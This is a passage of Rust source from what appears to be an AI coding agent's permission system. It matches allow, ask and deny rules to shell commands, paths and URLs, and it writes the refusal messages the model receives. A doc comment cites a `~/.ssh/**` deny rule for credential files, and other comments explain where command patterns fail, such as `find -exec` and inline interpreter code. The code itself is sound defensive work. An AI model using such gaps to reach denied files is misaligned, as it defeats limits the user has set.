    /// The allow step: every part of the subject must be covered.
    fn allowed(&self, tool: &str, subject: &Subject, root: &Path) -> Verdict {
        let rules: Vec<&Entry> = self.allow.iter().filter(|e| e.rule.names(tool)).collect();
        let verdict = |decision, by: Option<&Entry>, notes| Verdict {
            decision,
            by: by.map(Entry::matched),
            notes,
        };
        // A whole-tool rule needs no reading of the subject.
        if let Some(entry) = rules.iter().find(|e| e.rule.pattern.is_none()) {
            return verdict(Decision::Allow, Some(entry), Vec::new());
        }
        let find = |matches: &dyn Fn(&str) -> bool| {
            rules
                .iter()
                .copied()
                .find(|e| e.rule.pattern.as_deref().is_some_and(matches))
        };
        match subject {
            Subject::Bash {
                parts: Err(why), ..
            } => verdict(
                Decision::Ask,
                None,
                vec![format!(
                    "the command has {why}, which cannot be followed with confidence: \
                     allow rules do not apply to it"
                )],
            ),
            Subject::Bash {
                parts: Ok(parts), ..
            } => {
                let mut by = None;
                let mut notes = Vec::new();
                let mut covered = true;
                for part in parts.iter().filter(|p| !p.wrapper) {
                    let line = shell::render(&part.words);
                    if let Some(blocker) = part.blocker {
                        covered = false;
                        notes.push(format!(
                            "`{line}` {blocker}: allow rules do not apply to it"
                        ));
                        continue;
                    }
                    let form = shell::render(shell::allow_form(&part.words));
                    match find(&|p| bash_match(p, &form)) {
                        Some(entry) => {
                            notes.push(format!("`{line}` is allowed by `{}`", entry.rule.text));
                            by = by.or(Some(entry));
                        }
                        None => {
                            covered = false;
                            notes.push(format!("no allow rule covers `{line}`"));
                        }
                    }
                }
                match by {
                    Some(entry) if covered => verdict(Decision::Allow, Some(entry), notes),
                    _ => verdict(Decision::Default, None, notes),
                }
            }
            Subject::Paths(paths) => {
                let found: Vec<Option<&Entry>> = paths
                    .iter()
                    .map(|path| find(&|p| self.path_match(p, &path.written, root)))
                    .collect();
                match found.first() {
                    Some(Some(first)) if found.iter().all(Option::is_some) => {
                        verdict(Decision::Allow, Some(first), Vec::new())
                    }
                    _ => verdict(Decision::Default, None, Vec::new()),
                }
            }
            Subject::Walk {
                start, reach, json, ..
            } => {
                let covered = |p: &str| match (json_pattern(p), reach) {
                    (true, _) => wild(p, json),
                    (false, Reach::Itself) => self.path_match(p, start, root),
                    // What it reads below must be covered too.
                    (false, _) => self.covers(p, start, root),
                };
                match find(&covered) {
                    Some(entry) => verdict(Decision::Allow, Some(entry), Vec::new()),
                    None => verdict(Decision::Default, None, Vec::new()),
                }
            }
            Subject::Url { url, host } => match find(&|p| url_match(p, url, host.as_deref())) {
                Some(entry) => verdict(Decision::Allow, Some(entry), Vec::new()),
                None => verdict(Decision::Default, None, Vec::new()),
            },
            Subject::Json(json) => match find(&|p| wild(p, json)) {
                Some(entry) => verdict(Decision::Allow, Some(entry), Vec::new()),
                None => verdict(Decision::Default, None, Vec::new()),
            },
        }
    }

    /// Whether the path glob `pattern` of a deny or an ask rule names the
    /// absolute `path`. Such a rule is read more widely than an allow rule
    /// ([`path_match`](Self::path_match)), since it is about a file and
    /// not about a spelling: a directory it writes out that is a symlink
    /// also stands for where the link leads ([`real_variant`]), and on a
    /// system whose files answer to any case, so does the rule
    /// ([`FOLD_CASE`]). The caller holds `path` both ways too ([`Spot`]).
    fn names_path(&self, pattern: &str, path: &Path, root: &Path) -> bool {
        named(&self.restricting(pattern, root), path, FOLD_CASE)
    }

    /// The globs a deny or an ask rule's path `pattern` stands for: the
    /// pattern, what is under it — a pattern naming a directory covers
    /// that — and both again where the pattern is spelled through a
    /// symlink.
    fn restricting(&self, pattern: &str, root: &Path) -> Vec<String> {
        let Some(glob) = path_glob(pattern, root, self.home.as_deref()) else {
            return Vec::new();
        };
        let real = real_variant(&glob);
        let mut globs = Vec::new();
        for glob in [Some(glob), real].into_iter().flatten() {
            globs.push(format!("{glob}/**"));
            globs.push(glob);
        }
        globs
    }

    /// Whether the path glob `pattern` matches the absolute `path`.
    fn path_match(&self, pattern: &str, path: &Path, root: &Path) -> bool {
        let Some(glob) = path_glob(pattern, root, self.home.as_deref()) else {
            return false;
        };
        // The pattern itself, or — naming a directory — anything under it.
        [glob.clone(), format!("{glob}/**")].iter().any(|g| {
            GlobBuilder::new(g)
                .literal_separator(true)
                .build()
                .is_ok_and(|g| g.compile_matcher().is_match(path))
        })
    }

    /// Whether the path glob `pattern` could match something a tool that
    /// reads `reach` below the directory `dir` would come to.
    fn reaches(&self, pattern: &str, dir: &Path, reach: Reach, root: &Path) -> bool {
        let Some(glob) = path_glob(pattern, root, self.home.as_deref()) else {
            return false;
        };
        let real = real_variant(&glob);
        reach != Reach::Itself
            && [Some(glob), real]
                .iter()
                .flatten()
                .any(|glob| glob_reaches(glob, dir, reach == Reach::All))
    }

    /// Whether the path glob `pattern` covers the directory `dir` and all
    /// that is below it: it matches `dir` as it would a file there (a
    /// pattern naming a directory covers what is under it), or it is
    /// `<something matching dir>/**`.
    fn covers(&self, pattern: &str, dir: &Path, root: &Path) -> bool {
        if self.path_match(pattern, dir, root) {
            return true;
        }
        path_glob(pattern, root, self.home.as_deref())
            .as_deref()
            .and_then(|glob| glob.strip_suffix("/**"))
            .is_some_and(|head| {
                GlobBuilder::new(head)
                    .literal_separator(true)
                    .build()
                    .is_ok_and(|g| g.compile_matcher().is_match(dir))
            })
    }

    /// The rules "always" would save for this call: the narrowest that let
    /// it (and its like) through, or none when no narrow rule makes sense —
    /// the call is then allowed once. For a compound command, one rule per
    /// part that is not already allowed.
    pub fn propose(&self, tool: &str, args: &Value, root: &Path) -> Vec<String> {
        match Subject::of(tool, args, root) {
            Subject::Bash { parts: Err(_), .. } => Vec::new(),
            Subject::Bash {
                parts: Ok(parts), ..
            } => {
                let mut rules = Vec::new();
                for part in parts.iter().filter(|p| !p.wrapper) {
                    if part.blocker.is_some() {
                        return Vec::new();
                    }
                    let words = shell::allow_form(&part.words);
                    let form = shell::render(words);
                    let has_rule = self.allow.iter().any(|e| {
                        e.rule.names(tool)
                            && e.rule
                                .pattern
                                .as_deref()
                                .is_none_or(|p| bash_match(p, &form))
                    });
                    if has_rule {
                        continue;
                    }
                    let Some(rule) = propose_bash(words) else {
                        return Vec::new();
                    };
                    if !rules.contains(&rule) {
                        rules.push(rule);
                    }
                }
                rules
            }
            Subject::Paths(paths) => paths
                .iter()
                .filter_map(|p| p.written.to_str())
                .map(|p| format!("{tool}({})", globset::escape(p)))
                .collect(),
            // The directory it started from, which covers what is below.
            Subject::Walk { start, .. } => start
                .to_str()
                .map(|p| format!("{tool}({})", globset::escape(p)))
                .into_iter()
                .collect(),
            Subject::Url { host, .. } => host
                .map(|h| format!("{tool}(domain:{h})"))
                .into_iter()
                .collect(),
            // A script granted paths outside the project: no rule. One for
            // `node` would let every later script go anywhere it names, and
            // a pattern over the arguments cannot pin the paths down.
            Subject::Json(_) if tool == "node" && crate::js::declares_paths(args) => Vec::new(),
            // MCP tools and the rest: the tool, by name.
            Subject::Json(_) => vec![tool.to_string()],
        }
    }

    /// The active rules by source, for `/permissions`.
    pub fn listing(&self, root: &Path) -> Vec<String> {
        let mut out = vec!["permission rules (deny wins, then ask, then allow):".to_string()];
        for source in [Source::Project, Source::User] {
            out.push(format!("  {}:", source.describe(root)));
            let before = out.len();
            for (name, list) in [
                ("deny ", &self.deny),
                ("ask  ", &self.ask),
                ("allow", &self.allow),
            ] {
                out.extend(
                    list.iter()
                        .filter(|e| e.source == source)
                        .map(|e| format!("    {name} {}", e.rule.text)),
                );
            }
            if out.len() == before {
                out.push("    (none)".to_string());
            }
        }
        out.extend(self.problems.iter().map(|p| format!("  ! {p}")));
        // What plan mode takes on the user's word: not rules, and in force
        // like them.
        if !self.reads.is_empty() {
            out.push(format!(
                "plan mode: taken to only read, besides what atelier knows to ([plan] reads): {}",
                self.reads_listed()
            ));
        }
        out.push(match self.reviewer() {
            Some(setup) => setup.describe(root),
            None => "approval reviewer: off".to_string(),
        });
        out
    }

    /// What `permissions check` says of a `bash` command that may run while
    /// a deny rule of `read` is in force: the rule does not hold a
    /// command, and what does. `None` without such a rule.
    ///
    /// A command reads the files it likes — `cat`, an interpreter, a build
    /// — and no pattern over its text tells every command that would. What
    /// it can reach is the sandbox's to say: in the guest, the project and
    /// nothing else of the host (`docs/sandbox.md`).
    fn commands_read(&self, args: &Value, root: &Path) -> Option<String> {
        let rules: Vec<String> = (self.deny.iter())
            .filter(|e| e.rule.names("read"))
            .filter(|e| !e.rule.pattern.as_deref().is_some_and(json_pattern))
            .map(|e| format!("`{}`", e.rule.text))
            .collect();
        if rules.is_empty() {
            return None;
        }
        let rules = rules.join(", ");
        let on_host = args.get("sandbox") == Some(&Value::Bool(false));
        let sandboxed = matches!(crate::sandbox::state(root), crate::sandbox::State::Ready(_));
        let docs = "docs/permissions.md, \"What a `read` rule covers\"";
        Some(match sandboxed && !on_host {
            false => format!(
                "a `read` deny rule does not hold `bash`: this command runs on the host, \
                 outside the sandbox, where it can read the files {rules} name{} like any \
                 file of yours, and no `bash` rule tells every command that would. In the \
                 sandbox a command has the project and nothing else of your files ({docs})",
                if rules.contains(", ") { "" } else { "s" }
            ),
            true => format!(
                "a `read` deny rule does not hold `bash`: in the sandbox this command has \
                 the project, with the files {rules} name{} in it, and nothing else of your \
                 files ({docs})",
                if rules.contains(", ") { "" } else { "s" }
            ),
        })
    }
}

/// The rule "always" saves for one simple command: its first word, or first
/// two for programs with subcommands, plus ` *` when arguments followed.
fn propose_bash(words: &[String]) -> Option<String> {
    let assigned = words.iter().take_while(|w| shell::is_assignment(w)).count();
    let cmd = &words[assigned..];
    let program = shell::basename(cmd.first()?);
    if LAUNCHERS.contains(&program) {
        return None;
    }
    // `find … -exec` runs anything.
    if cmd
        .iter()
        .any(|w| matches!(w.as_str(), "-exec" | "-execdir" | "-ok" | "-okdir"))
    {
        return None;
    }
    let keep = if INTERPRETERS.contains(&program) {
        // Only `python script.py …`: an option first means inline code, a
        // module, or stdin.
        if cmd.get(1).is_none_or(|arg| arg.starts_with('-')) {
            return None;
        }
        2
    } else if EXACT_ONLY.contains(&program) {
        cmd.len()
    } else if SUBCOMMAND_TOOLS.contains(&program) {
        match cmd.get(1) {
            None => 1,
            Some(sub)
                if sub.starts_with(|c: char| c.is_ascii_lowercase())
                    && sub
                        .chars()
                        .all(|c| c.is_ascii_alphanumeric() || "-_:".contains(c)) =>
            {
                2
            }
            // `git -C dir …`: the subcommand is somewhere behind options, and
            // `git *` would be far too wide.
            Some(_) => return None,
        }
    } else {
        1
    };
    let prefix = &words[..assigned + keep];
    // A word the rule syntax would read differently than the shell did.
    if prefix
        .iter()
        .any(|w| w.is_empty() || w.contains(|c: char| c.is_whitespace() || "*$`".contains(c)))
    {
        return None;
    }
    let mut rule = prefix.join(" ");
    if words.len() > prefix.len() {
        rule.push_str(" *");
    }
    Some(format!("bash({rule})"))
}

/// `*`-wildcard match of the whole of `text`: `*` is any run of characters
/// (none included), everything else is literal.
pub(crate) fn wild(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0, 0);
    // Where to resume after the last `*` when a literal run fails.
    let mut star: Option<(usize, usize)> = None;
    while ti < t.len() {
        if p.get(pi) == Some(&'*') {
            star = Some((pi, ti));
            pi += 1;
        } else if p.get(pi) == Some(&t[ti]) {
            pi += 1;
            ti += 1;
        } else if let Some((sp, st)) = star {
            star = Some((sp, st + 1));
            pi = sp + 1;
            ti = st + 1;
        } else {
            return false;
        }
    }
    p[pi..].iter().all(|&c| c == '*')
}

/// Match a `bash` pattern against a command line (words joined by single
/// spaces). A trailing `*` is "and any arguments": the text before it must
/// match whole words, so `git diff *` — and `git diff*` — match `git diff`
/// and `git diff --stat` but not `git diffx`. Any other `*` is a plain
/// wildcard.
fn bash_match(pattern: &str, line: &str) -> bool {
    let pattern = pattern.split_whitespace().collect::<Vec<_>>().join(" ");
    match pattern.strip_suffix('*') {
        Some(head) => {
            let head = head.trim_end();
            head.is_empty() || wild(head, line) || wild(&format!("{head} *"), line)
        }
        None => wild(&pattern, line),
    }
}

/// The absolute glob a path pattern stands for: `~/…` under `home`, `/…` as
/// is, one with a `/` under the project root (leading `./` and `../`
/// resolved), and a bare name in any directory.
fn path_glob(pattern: &str, root: &Path, home: Option<&Path>) -> Option<String> {
    let escaped = |p: &Path| p.to_str().map(globset::escape);
    let pattern = match pattern.trim_end_matches('/') {
        "" => "/",
        trimmed => trimmed,
    };
    if pattern == "~" {
        return escaped(home?);
    }
    if let Some(rest) = pattern.strip_prefix("~/") {
        return Some(format!("{}/{rest}", escaped(home?)?));
    }
    if pattern.starts_with('/') {
        return Some(pattern.to_string());
    }
    if !pattern.contains('/') {
        return Some(format!("**/{pattern}"));
    }
    let mut base = root.to_path_buf();
    let mut rest = pattern;
    loop {
        if let Some(r) = rest.strip_prefix("./") {
            rest = r;
        } else if let Some(r) = rest.strip_prefix("../") {
            base.pop();
            rest = r;
        } else {
            break;
        }
    }
    Some(format!("{}/{rest}", escaped(&base)?))
}

/// Whether a pattern on a directory tool is one written for the tool's JSON
/// arguments, which is what those tools were matched on before their rules
/// read paths: it holds a `"`, as no path worth a rule does and every such
/// pattern did (`*"path":"vendor*`). It keeps matching the arguments, so a
/// deny rule written that way goes on refusing what it refused.
fn json_pattern(pattern: &str) -> bool {
    pattern.contains('"')
}

/// Whether one of `globs` matches the absolute `path`; with `fold`, in any
/// case.
fn named(globs: &[String], path: &Path, fold: bool) -> bool {
    globs.iter().any(|glob| {
        GlobBuilder::new(glob)
            .literal_separator(true)
            .case_insensitive(fold)
            .build()
            .is_ok_and(|glob| glob.compile_matcher().is_match(path))
    })
}

/// The absolute glob `glob` as it reads where the directories it spells
/// out lead: a rule written `~/.ssh/**` in a home that is a symlink names
/// the same files as one written with the home's real path, and a call may
/// reach them by either. `None` when the glob spells out no symlink — and
/// for one that starts with a wildcard, which names no directory.
fn real_variant(glob: &str) -> Option<String> {
    let mut literal = PathBuf::from("/");
    let mut parts = glob.split('/').filter(|part| !part.is_empty()).peekable();
    // As far as the glob is plain names. An escaped character ends that as
    // well: such a directory is left as it is written.
    while let Some(part) =
        parts.next_if(|part| !part.contains(['*', '?', '[', ']', '{', '}', '\\']))
    {
        literal.push(part);
    }
    let real = globset::escape(led_to(&literal)?.to_str()?);
    let rest: Vec<&str> = parts.collect();
    Some(match rest.is_empty() {
        true => real,
        false => format!("{}/{}", real.trim_end_matches('/'), rest.join("/")),
    })
}

/// The files a call of `tool` would show the contents of, by the paths its
/// arguments name, and how far below each it reads: what `read`'s deny and
/// ask rules are held against, since a file `read` may not open is not
/// shown by another tool either ([`Policy::read_keeps`]).
///
/// `read` itself is not here: its own rules are its subject. `grep` shows
/// the lines of what it searches, and `semantic_search` the chunks nearest
/// a question. `symbols` quotes the file it is pointed at, and a `node`
/// script reads the paths it was granted (all three come to files nobody
/// named, which their screen is for: see [`screen`]). The media tools send
/// the file they are given to a model and return what it made of it.
///
/// An edit is here only when a CLI backend's own tool makes it
/// ([`Runs::Elsewhere`]). Atelier's `edit`, `multiedit`, `notebook_edit`
/// and `apply_patch` change a file without showing what they did not put
/// there, so a `read` rule does not stop them; what another program's edit
/// prints of the file afterwards is not atelier's to decide, and such an
/// edit is held to `read`'s rules whole. (A `write` replaces the file and
/// has nothing of it to show.)
fn shown(
    tool: &str,
    args: &Value,
    root: &Path,
    runs: Runs,
    subject: &Subject,
) -> Vec<(Spot, Reach)> {
    // One path, or a list of them.
    let all = |key: &str| -> Vec<String> {
        match args.get(key) {
            Some(Value::String(path)) => vec![path.clone()],
            Some(Value::Array(paths)) => (paths.iter())
                .filter_map(|path| path.as_str().map(str::to_string))
                .collect(),
            _ => Vec::new(),
        }
    };
    // The one path a tool takes.
    let one = || -> Vec<String> {
        (tools::path_arg(args).ok().map(str::to_string))
            .into_iter()
            .collect()
    };
    let files = |named: Vec<String>| -> Vec<(Spot, Reach)> {
        (named.iter())
            .filter(|path| !path.trim().is_empty())
            .map(|path| (Spot::of(root, path), Reach::Itself))
            .collect()
    };
    match tool {
        "grep" => match subject {
            Subject::Walk {
                start, led, reach, ..
            } => {
                let spot = Spot {
                    written: start.clone(),
                    led: led.clone(),
                };
                vec![(spot, *reach)]
            }
            _ => Vec::new(),
        },
        "symbols" => files(one()),
        // A media tool sends its file to a model, whose answer — the text
        // on a scan, what a recording says — comes back as the result.
        "ocr" | "depth" | "transcribe" | "isolate_voice" => files(one()),
        "image_edit" => files([all("image"), all("mask")].concat()),
        "video_generate" => files([all("first_frame"), all("last_frame")].concat()),
        // A search of every path it is given, and of the project without
        // one: what it finds is quoted, and sent to the embedding model.
        "semantic_search" => {
            let mut starts = all("paths");
            if starts.is_empty() {
                starts.push(".".to_string());
            }
            (starts.iter())
                .map(|path| {
                    let spot = Spot::of(root, path);
                    let reach = match spot.written.is_file() {
                        true => Reach::Itself,
                        false => Reach::All,
                    };
                    (spot, reach)
                })
                .collect()
        }
        // The paths a script asks for by name, each with all that is
        // under it. (What it reads besides is asked about as it runs.)
        "node" => match crate::js::Grants::parse(args, root) {
            Ok(grants) => (grants.read.into_iter().chain(grants.write))
                .map(|written| {
                    let spot = Spot {
                        led: led_to(&written),
                        written,
                    };
                    (spot, Reach::All)
                })
                .collect(),
            Err(_) => Vec::new(),
        },
        "edit" | "multiedit" | "notebook_edit" if runs == Runs::Elsewhere => files(one()),
        "apply_patch" if runs == Runs::Elsewhere => files(tools::apply_patch::target_paths(args)),
        _ => Vec::new(),
    }
}

/// Whether the absolute glob `glob` could match a path below the directory
/// `dir`: at any depth (`deep`), or one of its entries. Both are read one
/// path component at a time: a `**` component stands for any number of
/// them, any other for exactly one. A glob that cannot be read that way (an
/// alternation, which may hold a `/`) counts as reaching — this only ever
/// restricts.
fn glob_reaches(glob: &str, dir: &Path, deep: bool) -> bool {
    if glob.contains('{') {
        return true;
    }
    let mut parts: Vec<&str> = glob.split('/').filter(|c| !c.is_empty()).collect();
    // `dir/**` is what is inside `dir`, not `dir`: at least one component.
    if parts.last() == Some(&"**") {
        parts.insert(parts.len() - 1, "*");
    }
    let fits = |part: &str, name: &str| {
        GlobBuilder::new(part)
            .literal_separator(true)
            .case_insensitive(FOLD_CASE)
            .build()
            .map_or(true, |g| g.compile_matcher().is_match(name))
    };
    // How many of `parts` may have been used up by the components of `dir`
    // read so far; a `**` may also be used up by none.
    let skip = |at: &mut Vec<usize>| {
        let mut i = 0;
        while i < at.len() {
            let next = at[i] + 1;
            if parts.get(at[i]) == Some(&"**") && !at.contains(&next) {
                at.push(next);
            }
            i += 1;
        }
    };
    let mut at = vec![0];
    skip(&mut at);
    for name in dir.components().filter_map(|c| match c {
        std::path::Component::Normal(name) => Some(name.to_string_lossy()),
        _ => None,
    }) {
        let mut next = Vec::new();
        for &i in &at {
            let step = match parts.get(i) {
                Some(&"**") => i,
                Some(part) if fits(part, &name) => i + 1,
                _ => continue,
            };
            if !next.contains(&step) {
                next.push(step);
            }
        }
        skip(&mut next);
        at = next;
    }
    if deep {
        // Something of the glob is left for a path that goes on past `dir`.
        return at.iter().any(|&i| i < parts.len());
    }
    // One more component, whatever its name, and the glob is used up.
    let mut entry: Vec<usize> = at
        .iter()
        .filter(|&&i| i < parts.len())
        .map(|&i| if parts[i] == "**" { i } else { i + 1 })
        .collect();
    skip(&mut entry);
    entry.contains(&parts.len())
}

/// The host of an `http(s)` URL, lowercased — `None` when it can't be read
/// with certainty (a rule on the domain then does not match).
fn url_host(url: &str) -> Option<String> {
    if url.contains(|c: char| c.is_whitespace() || c.is_control() || c == '\\') {
        return None;
    }
    let (_, rest) = url.split_once("://")?;
    let authority = rest.split(['/', '?', '#']).next()?;
    // `user:pass@host`: the host is what follows the last `@`.
    let host_port = authority.rsplit('@').next()?;
    let host = match host_port.strip_prefix('[') {
        Some(v6) => v6.split(']').next()?,
        None => host_port.split(':').next()?,
    };
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    (!host.is_empty()).then_some(host)
}

/// Match a `web_fetch` pattern: `domain:example.com` (that host or a
/// subdomain; with a `*`, a wildcard over the host), else a wildcard over the
/// URL.
fn url_match(pattern: &str, url: &str, host: Option<&str>) -> bool {
    let Some(domain) = pattern.strip_prefix("domain:") else {
        return wild(pattern, url);
    };
    let domain = domain.trim().trim_end_matches('.').to_ascii_lowercase();
    let Some(host) = host else { return false };
    if domain.contains('*') {
        wild(&domain, host)
    } else {
        host == domain || host.ends_with(&format!(".{domain}"))
    }
}

/// A tool call up for approval.
pub struct Request<'a> {
    pub tool: &'a str,
    /// Its arguments, as the JSON text the model sent.
    pub arguments: &'a str,
    /// The tool's own default for this call
    /// ([`Tool::requires_approval_in`](crate::tools::Tool::requires_approval_in)).
    pub needs_approval: bool,
    /// A `pre_tool` hook approved the call: nobody is asked, but deny rules
    /// still refuse.
    pub hook_allowed: bool,
    /// The hooks whose `permission_request` may answer in the user's place.
    pub hooks: Option<&'a crate::hooks::Hooks>,
    /// Whether the call can modify something
    /// ([`Tool::mutates`](crate::tools::Tool::mutates)).
    pub mutates: bool,
}

/// Who runs a call once the rules let it through. It matters for the
/// directory tools (`grep`, `glob`, `ls`, `tree`), whose calls come to
/// paths below the one they start from: a rule that names some of those
/// can have them left out of the search only by a runner that does that.
/// Where none does, the call stands for all it would come to and is
/// refused whole.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Runs {
    /// The session that decides the call, with its own tools: it leaves
    /// out what the rules name below the start — the tool's own deny
    /// rules, and for `grep` the deny and ask rules of `read` (see
    /// [`screen`]). Only a rule that matches the start itself refuses.
    Here,
    /// A runner of atelier's tools that is handed no screen: a deny rule
    /// of the tool that names something below the start refuses the call.
    /// (A subagent's call is not this any more: its parent decides it as
    /// [`Here`](Runs::Here) and hands it the screen — see
    /// `agent::subagent`.)
    Child,
    /// Something that leaves nothing out: a CLI backend's own tool, which
    /// only asks whether it may run. A deny rule that names something
    /// below the start refuses the call — the tool's own, and for `grep`
    /// those of `read`, whose ask rules ask.
    Elsewhere,
}

/// What happens to a call: the rules and the mode, combined.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Ruling {
    /// Runs without asking.
    Run,
    /// The user is asked.
    Ask,
    /// A deny rule refuses it.
    Denied,
    /// Plan mode refuses it.
    Planning,
}

/// Decide a call under `policy` and `mode`, without side effects: the one
/// place rules and modes meet. The [`Verdict`] is what the rules alone said.
/// The call is judged whole ([`Policy::decide`]).
pub fn judge(
    policy: &Policy,
    mode: Mode,
    req: &Request,
    args: &Value,
    root: &Path,
) -> (Ruling, Verdict) {
    judge_as(policy, mode, req, args, root, Runs::Child)
}

/// [`judge`], given who `runs` the call ([`Policy::decide_as`]).
fn judge_as(
    policy: &Policy,
    mode: Mode,
    req: &Request,
    args: &Value,
    root: &Path,
    runs: Runs,
) -> (Ruling, Verdict) {
    let verdict = policy.decide_as(req.tool, args, root, runs);
    let ruling = match verdict.decision {
        Decision::Deny => Ruling::Denied,
        _ if mode == Mode::Delegate
            && (req.tool == "task"
                // The user's opt-in Git vault is independent of the host checkout.
                || (req.mutates && !matches!(req.tool, "vm_task" | "vm_test" | "vm_git" | "brain"))) =>
        {
            Ruling::Planning
        }
        _ if mode == Mode::Plan
            && req.mutates
            && !(req.tool == "bash" && plan_bash(policy, args, root) == PlanBash::Runs) =>
        {
            Ruling::Planning
        }
        Decision::Allow => Ruling::Run,
        Decision::Ask if mode == Mode::Yolo => Ruling::Run,
        // A redirect that stays with the resource its fetch was approved
        // for goes ahead under that approval.
        Decision::Ask | Decision::Default if follows_unasked(policy, req, args, root, &verdict) => {
            Ruling::Run
        }
        Decision::Ask => Ruling::Ask,
        Decision::Default => {
            // `ask-edits`: a modifying tool asks even where confinement
            // would let it run.
            let asks = req.needs_approval || (mode == Mode::AskEdits && req.mutates);
            if asks && mode != Mode::Yolo {
                Ruling::Ask
            } else {
                Ruling::Run
            }
        }
    };
    (ruling, verdict)
}

/// Whether a call the rules do not allow outright is a redirect that needs
/// no asking about: one that keeps its fetch with the same resource (see
/// [`redirect::same_resource`]), where the rules have nothing new to say of
/// the address — no rule names it, or the ask rule that does is the one
/// that named the address it comes from, under which that one was decided.
/// (A deny rule has refused the call before this is asked.)
fn follows_unasked(
    policy: &Policy,
    req: &Request,
    args: &Value,
    root: &Path,
    verdict: &Verdict,
) -> bool {
    let Some((from, to)) = redirect::of(req.tool, args) else {
        return false;
    };
    if !redirect::same_resource(from, to) {
        return false;
    }
    let Some(asks) = &verdict.by else {
        return true;
    };
    let mut origin = args.clone();
    origin["url"] = Value::from(from);
    let before = policy.decide(req.tool, &origin, root);
    before.decision == Decision::Ask && before.by.as_ref() == Some(asks)
}

/// What plan mode makes of a `bash` call.
#[derive(Debug, PartialEq, Eq)]
enum PlanBash {
    /// The one modifying call plan mode lets through.
    Runs,
    /// No allow rule with a pattern covers the command in full.
    Unnamed,
    /// The rules cover it, but it is not known to only read: why, for each
    /// part that is not.
    Writes(Vec<String>),
}

/// Whether plan mode runs a `bash` call: when allow rules with a pattern
/// cover the command in full, and every command in it is known to only read
/// ([`readonly`]) or vouched for as such (`[plan] reads`, see
/// [`Policy::objection`]). Such a rule names the command, and an allow never covers
/// a part that writes to a file, sets variables or cannot be followed (see
/// [`Policy::allowed`]); a whole-tool `bash` rule names nothing, so the
/// command is judged as if only the rules with a pattern were there. But a
/// rule says who may run a program, not what the program does — `bash(git
/// *)` covers `git push` — so the command is read as well.
fn plan_bash(policy: &Policy, args: &Value, root: &Path) -> PlanBash {
    if policy.naming_rules().decide("bash", args, root).decision != Decision::Allow {
        return PlanBash::Unnamed;
    }
    let command = args.get("command").and_then(Value::as_str).unwrap_or("");
    // Followed, or no rule would have covered it.
    let Ok(parts) = shell::split(command) else {
        return PlanBash::Unnamed;
    };
    let mut writes: Vec<String> = parts
        .iter()
        // A plain `sh -c '…'` is its script, whose commands are parts.
        .filter(|part| !part.wrapper)
        .filter_map(|part| policy.objection(part))
        .collect();
    if args["persist_packages"] == true {
        writes.push("`persist_packages` keeps what the command changes in the sandbox".into());
    }
    if writes.is_empty() {
        PlanBash::Runs
    } else {
        PlanBash::Writes(writes)
    }
}

/// For `permissions check`, about a `bash` call in plan mode: one line for
/// each of its commands that is taken to only read on the user's word
/// rather than atelier's, and whether one of them is on nobody's.
fn vouched_notes(policy: &Policy, args: &Value, root: &Path) -> (Vec<String>, bool) {
    let command = args.get("command").and_then(Value::as_str).unwrap_or("");
    let parts = shell::split(command).unwrap_or_default();
    let (mut notes, mut unknown) = (Vec::new(), false);
    for part in parts.iter().filter(|part| !part.wrapper) {
        match policy.reading(part) {
            Reading::Vouched(by) => notes.push(format!(
                "  `{}` is taken to only read: `{}` in [plan] reads ({})",
                shell::render(&part.words),
                by.pattern,
                by.source.describe(root)
            )),
            Reading::Unknown(_) => unknown = true,
            Reading::Known | Reading::Computed(_) => {}
        }
    }
    (notes, unknown)
}

/// The tool result for a call plan mode refuses: what to do instead.
fn plan_refusal(policy: &Policy, mode: Mode, tool: &str, args: &Value, root: &Path) -> String {
    if mode == Mode::Delegate {
        return format!(
            "error: delegate mode: {tool} is unavailable. Use vm_test for commands and vm_task for changes. Review results with vm_git."
        );
    }
    let mut msg = format!(
        "error: plan mode: {tool} is not available — investigate with the read-only tools, \
         then present a plan; the user will switch modes to let you carry it out."
    );
    if tool == "bash" {
        msg.push_str(
            " (In plan mode bash runs only commands that a [permissions] allow rule names, \
             such as `bash(git log *)`, and that are known to only read",
        );
        // What the user vouches for is not something the model can guess.
        if !policy.reads.is_empty() {
            let commands: Vec<String> = (policy.reads.iter())
                .map(|v| format!("`{}`", v.pattern))
                .collect();
            msg.push_str(&format!(
                " — by atelier, or on the user's word, which these have: {}",
                commands.join(", ")
            ));
        }
        match plan_bash(policy, args, root) {
            PlanBash::Writes(why) => msg.push_str(&format!(
                ". A rule covers this one, but {}.)",
                why.join("; ")
            )),
            _ => msg.push_str("; no such rule covers this one.)"),
        }
    }
    msg
}

/// The tool result for a call a deny rule refuses.
fn deny_refusal(verdict: &Verdict, root: &Path) -> String {
    let rule = verdict
        .by
        .as_ref()
        .map(|by| format!(" `{}` ({})", by.rule, by.source.describe(root)))
        .unwrap_or_default();
    // A directory tool whose walk would come to what the rule names: the
    // call is refused, another start need not be.
    if let Some(note) = verdict.notes.first() {
        return format!(
            "error: refused by the permission rule{rule}: {note}. Start it from a directory \
             the rule does not cover. The user has ruled those paths out: do not go after \
             them another way."
        );
    }
    format!(
        "error: refused by the permission rule{rule}. The user has ruled this out: do not \
         retry it in another form — take an approach the rule does not cover, or ask the user."
    )
}

/// Whether `req` may run: applies the rules and the `mode`, and prompts
/// through `ui` when they (or the tool's default) say to ask. `Err` carries
/// the tool result for the model — which rule refused, that plan mode did, or
/// that the user did. "Always" saves a rule to the project's `atelier.toml`.
/// `trust` says whether the project's own allow rules count. `host` is the
/// way to the approval reviewer's model (see [`reviewer`]); without one,
/// nothing is reviewed.
///
/// `runs` says who runs the call if it may: a directory tool's is refused
/// for what a deny rule names below its start unless its runner leaves that
/// out ([`Runs`]).
#[allow(clippy::too_many_arguments)]
pub fn approve(
    settings: &mut Settings,
    root: &Path,
    mode: Mode,
    req: Request,
    runs: Runs,
    trust: &Trust,
    host: Option<&mut reviewer::Host>,
    ui: &mut dyn Ui,
) -> Result<(), String> {
    let policy = loaded(settings, trust, ui);
    approve_under(&policy, settings, root, mode, req, trust, host, ui, runs)
}

/// The rules in force for a session's own calls. Trouble with the rule
/// files is said once, not at every call.
fn loaded(settings: &Settings, trust: &Trust, ui: &mut dyn Ui) -> Policy {
    let policy = Policy::load(&trust.permissions(&settings.permissions))
        .vouching(&trust.plan_reads(&settings.plan.reads));
    static WARNED: AtomicBool = AtomicBool::new(false);
